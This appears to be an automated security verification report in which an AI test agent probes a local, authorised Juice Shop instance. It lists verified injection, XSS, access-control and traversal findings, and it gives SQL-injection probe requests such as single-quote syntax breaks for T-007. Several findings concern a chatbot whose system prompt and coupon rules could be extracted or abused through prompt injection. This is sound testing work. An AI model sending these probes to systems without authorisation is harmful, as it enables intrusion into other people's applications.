# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261224-095632/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-24 10:49 UTC · AppSec Verifier 0.1.0a1 (83fc175a, 2026-12-24) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-24 10:49 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 59/59 scheduled findings started (100%) · 77/81 runs including variants
- **Undecided** 12 insufficient evidence · 3 other · 2 no progress · 1 limit reached (by attempt)
- **Confirmed in code, no runtime result** 18 other · 14 insufficient evidence · 6 no progress (by attempt)
- **Test agent** 609 model calls · 5727.27s · $9.8556 at API prices
- **Technical QA** 68 model calls · 808.21s · $2.6680 at API prices
- **Presentation** 66 model calls · 736.17s · $1.2797 at API prices
- **Evidence QA** 37 model calls · 449.75s · $1.6131 at API prices

## Summary

🟥 **16 verified** · 🟥 1 verified without exploit · 🟦 24 confirmed in code · 🟨 16 undecided · ▫ 5 not tested · 67 unsupported or incomplete · 129 of 129 findings selected

**Confirmed by assessment severity** 4 critical · 7 high · 5 medium

**Shown without exploit by assessment severity** 1 high

**Findings requiring review (16)**

- [T-056](#t-056) · 1 open evidence issue
- [T-013](#t-013) · Technical QA needs attention
- [T-003](#t-003) · Technical QA needs attention
- [T-060](#t-060) · Technical QA needs attention
- [T-065](#t-065) · Technical QA needs attention
- [T-107](#t-107) · Technical QA needs attention
- [T-117](#t-117) · Technical QA needs attention
- [T-130](#t-130) · Technical QA needs attention
- [T-132](#t-132) · Technical QA needs attention
- [T-012](#t-012) · Technical QA needs attention
- [T-049](#t-049) · Technical QA needs attention
- [T-127](#t-127) · Technical QA needs attention
- [T-138](#t-138) · Technical QA needs attention
- [T-036](#t-036) · 3 open evidence issues
- [T-104](#t-104) · Technical QA needs attention
- [T-054](#t-054) · Technical QA needs attention

**Coverage gaps** 67 unsupported or incomplete · 3 missing prerequisites · 2 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 | 0 |
| NoSQL injection | 4 | 4 | 3 | 0 | 0 | 1 | 0 | 0 |
| Cross-Site Scripting (XSS) | 8 | 8 | 2 | 1 | 0 | 5 | 0 | 0 |
| Code injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 | 0 |
| Access control | 33 | 32 | 5 | 18 | 0 | 9 | 0 | 1 |
| Path traversal | 4 | 4 | 1 | 3 | 0 | 0 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 |
| Open redirect | 1 | 1 | 0 | 0 | 0 | 1 | 0 | 0 |
| Other | 67 | 0 | 0 | 0 | 0 | 0 | 0 | 67 |
| Session cookies | 3 | 0 | 0 | 0 | 0 | 0 | 3 | 0 |
| Command injection | 1 | 0 | 0 | 0 | 0 | 0 | 0 | 1 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for.

### SQL injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-007](#t-007) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-038](#t-038) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · SQL injection in login query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 3 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-044](#t-044) · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified (2 of 2 locations)** | [T-045](#t-045) · NoSQL $where injection in order tracking and product reviews | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-094](#t-094) · NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | **🟡 Medium → 🟠 High** | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided | [T-093](#t-093) · NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 13, where control 'baseline #1' got HTTP 404: the path or the baseline does not reach the handler. |

### Cross-Site Scripting (XSS) · 2 of 8 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-035](#t-035) · DOM XSS from search query trusted as HTML — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟥 **Verified (1 of 2 locations)** | [T-005](#t-005) · XSS through trusted HTML binding in about.component.html:51 | 🟡 Medium | The injected script ran in the browser. |
| 🟦 Confirmed in code | [T-085](#t-085) · XSS — track-result.component.ts:49 | 🟡 Medium | Runtime test: no result. No proof: the agent's negative verdict failed the proof check: cite distinct executed attempts for a negative verdict. |
| 🟨 Undecided | [T-031](#t-031) · Stored XSS in about page feedback gallery — about.component.ts:120 | 🟠 High | Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |
| 🟨 Undecided | [T-032](#t-032) · Stored XSS — administration.component.ts:74 | 🟠 High | No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt. |
| 🟨 Undecided | [T-033](#t-033) · Stored XSS in admin feedback table and dialog — administration.component.ts:92 | 🟠 High | No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt. |
| 🟨 Undecided | [T-034](#t-034) · Stored XSS — search-result.component.ts:113 | 🟠 High | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟨 Undecided | [T-144](#t-144) · Unsanitized server HTML rendered in data export — data-export.component.ts:58 | 🟢 Low | Agent's assessment: Source review confirms the sink (document.write of review.message/author echoed into exported userData, data-export.component.ts:58/72) and that review.message/author are stored unsanitized via POST / |

### Code injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-055](#t-055) · Code evaluation of stored username on profile page — routes/userProfile.ts:65 | **🔴 Critical → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** · 1 open evidence issue | [T-056](#t-056) · Code injection — routes/userProfile.ts:65 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟥 Verified without exploit (2 variants) | [T-039](#t-039) · Request body evaluated by notevil in vm — routes/b2bOrder.ts:23 | 🟠 High | Fresh unknown names in the declared input raised an evaluation error that names the language knows did not. |

### Access control · 5 of 32 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-057](#t-057) · Any authenticated user can list all user records — server.ts:393 | 🟠 High | A normal account got the same answer as the privileged account. |
| 🟥 **Verified** | [T-068](#t-068) · Product update endpoint missing authorization — server.ts:540 | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-102](#t-102) · User directory exposed to any authenticated — routes/authenticatedUsers.ts:25 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟥 **Verified** | [T-114](#t-114) · Unauthenticated directory listing and download of server logs — server.ts:304 | 🟡 Medium | Without a login the same answer as account-1, compared in code; a random path next to it: 200. |
| 🟥 **Verified** | [T-125](#t-125) · Authentication details endpoint lists all users to any logged-in — server.ts:638 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟦 Confirmed in code (3 locations) · Technical QA needs attention | [T-013](#t-013) · Insecure Direct Object Reference | 🔴 Critical | Runtime test: no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, which names an existing basket by id in its path. |
| 🟦 Confirmed in code (9 locations) · Technical QA needs attention | [T-003](#t-003) · Missing object ownership checks across address, basket, coupon, order and review | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose ide |
| 🟦 Confirmed in code | [T-059](#t-059) · Any authenticated user can read any user record by ID — server.ts:395 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite a read of the owner's record without a role. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-060](#t-060) · Unauthenticated read of any recycle record by id — server.ts:418 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the marker is visible without a login, so the resource is public. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-065](#t-065) · Encryption keys and logs served without authentication — server.ts:301 | 🟠 High | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code | [T-058](#t-058) · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | Runtime test: no result. Agent's assessment: Exploiting this finding requires performing a full WebAuthn registration ceremony with a software authenticator that produces a valid attestation for a credentialID chosen to  |
| 🟦 Confirmed in code | [T-067](#t-067) · Missing authorization on generated product and hint write — server.ts:538 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-107](#t-107) · Unauthenticated disclosure of application — routes/appConfiguration.ts:15 | 🟡 Medium | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-117](#t-117) · Unauthenticated recycle record read by id — routes/recycles.ts:14 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-130](#t-130) · Order tracking lookup lacks authentication — routes/trackOrder.ts:18 | 🟡 Medium | Runtime test: no result. Agent's assessment: The existing-record proof for T-130 requires an order id belonging to a normal account, obtainable via GET of the order collection (order-history) or any other GET. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-132](#t-132) · Basket item routes expose other users' baskets — server.ts:538 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no cited write of the owner carries the marker. |
| 🟦 Confirmed in code | [T-128](#t-128) · Basket item ownership check bypassed by duplicate — routes/basketItems.ts:42 | 🟡 Medium | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| 🟦 Confirmed in code | [T-135](#t-135) · Deluxe role granted without a payment check — routes/deluxe.ts:43 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps. |
| 🟦 Confirmed in code | [T-136](#t-136) · Any logged-in user can create products — server.ts:399 | 🟡 Medium | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| 🟦 Confirmed in code | [T-137](#t-137) · Hint update route is unguarded and accepts any fields — server.ts:538 | 🟡 Medium | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code | [T-108](#t-108) · Confidential rule embedded in chatbot system prompt — routes/chat.ts:105 | 🟡 Medium | Runtime test: no result. Agent's assessment: This finding concerns an LLM system prompt containing a confidential discount policy that could be extracted via prompt injection (CWE-200, LLM07). |
| 🟦 Confirmed in code | [T-109](#t-109) · Current user endpoint returns arbitrary fields — routes/currentUser.ts:58 | 🟡 Medium | Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never i |
| 🟦 Confirmed in code | [T-134](#t-134) · Coupon policy enforced only by LLM prompt — routes/chat.ts:101 | 🟡 Medium | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟨 Undecided · Technical QA needs attention | [T-012](#t-012) · Broken authorization — routes/memory.ts:15 | 🔴 Critical | No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt. |
| 🟨 Undecided (2 variants) · Technical QA needs attention | [T-049](#t-049) · Key, log and quarantine directories served — routes/keyServer.ts:14 | 🟠 High | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-041](#t-041) · Basket item update lacks ownership check — routes/basketItems.ts:68 | 🟠 High | No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟨 Undecided | [T-064](#t-064) · IDOR / broken object-level authorization — server.ts:512 | 🟠 High | No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt. |
| 🟨 Undecided | [T-069](#t-069) · Sensitive REST route registered without authentication — server.ts:679 | 🟠 High | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟨 Undecided | [T-110](#t-110) · Unauthenticated access to server log files — routes/logfileServer.ts:14 | 🟡 Medium | No proof: the test ran, but the request as account-1 was not answered with content. |
| 🟨 Undecided · Technical QA needs attention | [T-127](#t-127) · Authenticated users can list all complaints — server.ts:411 | 🟡 Medium | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided · Technical QA needs attention | [T-138](#t-138) · Admin configuration routes served without authentication — server.ts:644 | 🟡 Medium | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-129](#t-129) · Data export finds orders by vowel-masked email — routes/dataExport.ts:33 | 🟡 Medium | Agent stuck: the Verifier refused its steps repeatedly, the last a test plan the Verifier refused. A new run may get further. |

### Path traversal · 1 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 3 open evidence issues | [T-036](#t-036) · Data erasure render options built from request — routes/dataErasure.ts:104 | 🟠 High | The response contained the content of the marker file. |
| 🟦 Confirmed in code | [T-037](#t-037) · Zip upload extraction permits path traversal writes — routes/fileUpload.ts:34 | 🟠 High | Runtime test: no result. Agent's assessment: The http_request tool only supports string-valued form fields; it has no capability to attach binary file content with a filename for multipart file uploads, and there is no t |
| 🟦 Confirmed in code | [T-105](#t-105) · Null-byte bypass of FTP file type allow-list — routes/fileServer.ts:32 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding requires sending a path parameter containing a URL-encoded null byte (%00 or %2500) within the /ftp/:file route. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-104](#t-104) · Request-chosen layout path read by data erasure — routes/dataErasure.ts:107 | 🟡 Medium | Runtime test: no result. Agent's assessment: Source at routes/dataErasure.ts:104-107 shows req.body.layout passed through path.resolve and used in res.render with only a weak substring denylist (ftp, ctf.key, encryptionk |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code (2 variants) · Technical QA needs attention | [T-054](#t-054) · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |

### Template injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code | [T-046](#t-046) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Runtime test: no result. No proof: the test ran, but no syntax break raised a database error. |

### Open redirect · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-076](#t-076) · Redirect allowlist bypass — lib/insecurity.ts:136 | 🟡 Medium | Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-045](#t-045) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-094](#t-094) confirmed with a checked proof: likelihood Medium → High, severity Medium → High; [T-055](#t-055) confirmed with a checked proof: likelihood Medium → High; [T-056](#t-056) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-024"></a>T-024 · Hard-coded JWT private key and HMAC secret — lib/insecurity.ts:21 | 🔴 Critical | no test method for CWE-798 |
| <a id="t-070"></a>T-070 · Registration request body can set privileged role — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-001"></a>T-001 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-002"></a>T-002 · JWT Stored in localStorage | 🟠 High | no test method for CWE-922 |
| <a id="t-004"></a>T-004 · Unpinned third-party dependencies and actions in CI workflows | 🟠 High | no test method for CWE-829 |
| <a id="t-014"></a>T-014 · OAuth implicit flow without state or PKCE — login.component.ts:173 | 🟠 High | no test method for CWE-352 |
| <a id="t-015"></a>T-015 · OAuth access token sent in URL and not validated for this — user.service.ts:68 | 🟠 High | no test method for CWE-598 |
| <a id="t-016"></a>T-016 · Password reset accepts a security-question — forgot-password.component.ts:126 | 🟠 High | no test method for CWE-640 |
| <a id="t-017"></a>T-017 · Password reset accepts a security-question — forgot-password.component.ts:131 | 🟠 High | no test method for CWE-640 |
| <a id="t-018"></a>T-018 · Predictable password derived from e-mail for OAuth — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-019"></a>T-019 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-020"></a>T-020 · JWT decode used without signature verification — lib/insecurity.ts:56 | 🟠 High | no test method for CWE-345 |
| <a id="t-021"></a>T-021 · JWT verification does not pin the algorithm | 🟠 High | no test method for CWE-347 |
| <a id="t-022"></a>T-022 · JWT verify call missing algorithms allowlist — lib/insecurity.ts:189 | 🟠 High | no test method for CWE-347 |
| <a id="t-023"></a>T-023 · Password reset relies on guessable security — routes/resetPassword.ts:41 | 🟠 High | no test method for CWE-640 |
| <a id="t-025"></a>T-025 · Unsalted MD5 password hashing — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-916 |
| <a id="t-028"></a>T-028 · Passkey login issues session without successful — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-029"></a>T-029 · JWT verify call missing algorithms allowlist — routes/verify.ts:125 | 🟠 High | no test method for CWE-347 |
| <a id="t-030"></a>T-030 · Password change skips current password check — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-040"></a>T-040 · XML parser with external entities enabled — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-047"></a>T-047 · Passwords hashed with unsalted MD5 in User model — models/user.ts:73 | 🟠 High | no test method for CWE-328 |
| <a id="t-048"></a>T-048 · Session JWT stored in localStorage and flagless — login.component.ts:150 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-050"></a>T-050 · XML parser resolves external entities in uploads — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-052"></a>T-052 · Hardcoded TLS private key in Terraform — networking.tf:171 | 🟠 High | no test method for CWE-798 |
| <a id="t-053"></a>T-053 · TLS private key embedded in Terraform — terraform/networking.tf:171 | 🟠 High | no test method for CWE-798 |
| <a id="t-071"></a>T-071 · Chatbot coupon tool lacks server-side authorization — routes/chat.ts:185 | 🟠 High | no test method for CWE-1427 |
| <a id="t-072"></a>T-072 · TOTP verification lacks per-account attempt limit — server.ts:489 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-073"></a>T-073 · Login route has no attempt limiting — server.ts:633 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-074"></a>T-074 · Token expiry is not enforced by verify helper — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-345 |
| <a id="t-075"></a>T-075 · Password reset enforces no strength policy — routes/resetPassword.ts:26 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-077"></a>T-077 · Issued session tokens are never revoked server-side — lib/insecurity.ts:54 | 🟡 Medium | no test method for CWE-613 |
| <a id="t-078"></a>T-078 · Review creation accepts forged author — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-290 |
| <a id="t-079"></a>T-079 · Password change enforces no strength policy — routes/changePassword.ts:19 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-080"></a>T-080 · Hardcoded cookie-parser signing secret — server.ts:319 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-081"></a>T-081 · Release tag name interpolated into shell sed command — update-news-www.yml:19 | 🟡 Medium | This finding concerns a GitHub Actions workflow (update-news-www.yml) triggered by a 'release: published' event on the juice-shop source repository, where an unsanitized release tag_name is interpolated into a shell sed  |
| <a id="t-082"></a>T-082 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-083"></a>T-083 · Remote install script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-084"></a>T-084 · Untrusted npm Install/Postinstall Scripts Enabled | 🟡 Medium | no test method for CWE-506 |
| <a id="t-086"></a>T-086 · Wallet top-up credits unvalidated amount without payment — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-087"></a>T-087 · Cookie-authenticated data erasure request lacks — routes/dataErasure.ts:83 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-088"></a>T-088 · Missing CSRF protection on cookie-authenticated — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-089"></a>T-089 · Memory photo upload trusts client MIME type with no size limit — server.ts:741 | 🟡 Medium | no test method for CWE-434 |
| <a id="t-090"></a>T-090 · Complaint and recycle records accept UserId from body — server.ts:412 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-091"></a>T-091 · Feedback request body can set owner UserId — server.ts:436 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-092"></a>T-092 · Security answer creation accepts client-set UserId — server.ts:538 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-095"></a>T-095 · Stored review text returned to model as trusted tool result — routes/chat.ts:150 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-096"></a>T-096 · Client-supplied chat history passed to model unvalidated — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-097"></a>T-097 · Payment card numbers stored unprotected — models/card.ts:38 | 🟡 Medium | no test method for CWE-312 |
| <a id="t-098"></a>T-098 · TOTP secret stored in plaintext — models/user.ts:109 | 🟡 Medium | no test method for CWE-312 |
| <a id="t-099"></a>T-099 · Security answers hashed with hardcoded HMAC key — models/securityAnswer.ts:45 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-100"></a>T-100 · Passwords sent in GET query string — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-101"></a>T-101 · Hardcoded testing credential in login bundle — login.component.ts:73 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-103"></a>T-103 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-106"></a>T-106 · FTP file type check runs before null byte truncation — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-111"></a>T-111 · Security question endpoint enables account — routes/securityQuestion.ts:21 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-112"></a>T-112 · Plaintext HTTP listener without HTTPS redirect | 🟡 Medium | no test method for CWE-319 |
| <a id="t-113"></a>T-113 · Memories listing exposes joined user records without auth — routes/memory.ts:24 | 🟡 Medium | no test method for CWE-359 |
| <a id="t-115"></a>T-115 · Compute Resource With a Public IP Address — main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-116"></a>T-116 · Compute Resource With a Public IP Address — terraform/main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-118"></a>T-118 · Session token cookie issued without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-119"></a>T-119 · Unbounded wallet address set growth enables memory — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-120"></a>T-120 · Unvalidated socket payload type can crash — registerWebsocketEvents.ts:40 | 🟡 Medium | no test method for CWE-248 |
| <a id="t-121"></a>T-121 · Unauthenticated chat endpoint has no consumption limits — routes/chat.ts:204 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-122"></a>T-122 · Workflows lack explicit least-privilege token permissions — ci.yml:2 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-123"></a>T-123 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-124"></a>T-124 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-126"></a>T-126 · Chatbot coupon tool lacks server-side discount limit — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-131"></a>T-131 · Any authenticated user can delete any feedback — server.ts:538 | 🟡 Medium | The finding's only named request is DELETE /api/Feedbacks/:id. The Verifier's plan_test schema explicitly rejects DELETE as a change method, since the controller never sends a destructive DELETE request (VER-014 restrict |
| <a id="t-133"></a>T-133 · Deluxe upgrade succeeds with unrecognised payment mode — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-840 |
| <a id="t-139"></a>T-139 · Review author taken from request body — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-164"></a>T-164 · User exceeds a limit or a one-time entitlement — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-840 |
| <a id="t-165"></a>T-165 · Deployment lacks browser or transport protections | 🟡 Medium | no test method for CWE-693 |

## Tested findings

### SQL injection

<a id="t-007"></a>
#### 🟥 T-007 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-24 10:50 UTC | [F-007](../assessment/appsec-assessment-juice-shop-standard.html#t-007) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 3, 9: no engine error; balanced '"', steps 5, 11: no engine error; balanced '`', steps 7, 13: no engine error; syntax break "'", steps 2, 8: engine error; syntax break '"', steps 4, 10: no engine error; syntax break '`', steps 6, 12: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **3** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **4** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **9** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-1.png](evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-2.png](evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-007-8614c378589288f9-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 7, 10, 11, 12, 13.

```text
Test agent's account: Sending a single quote in the q parameter of GET /rest/products/search consistently triggers a backend SQL engine error (status 500), while an escaped/balanced pair of quotes or other non-SQL metacharacters (double-quote, backtick) return normal 200 responses. This asymmetric break-vs-balance behavior, reproduced twice, shows unsanitized string concatenation into the SQL query at search.ts:23.
```

**Attack · step 2** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: q=apple' triggers SQL engine error (first run)
Verifier's observation: engine error
⟦q=apple'⟧: unescaped single quote sent as the literal-breaking payload
```

```http
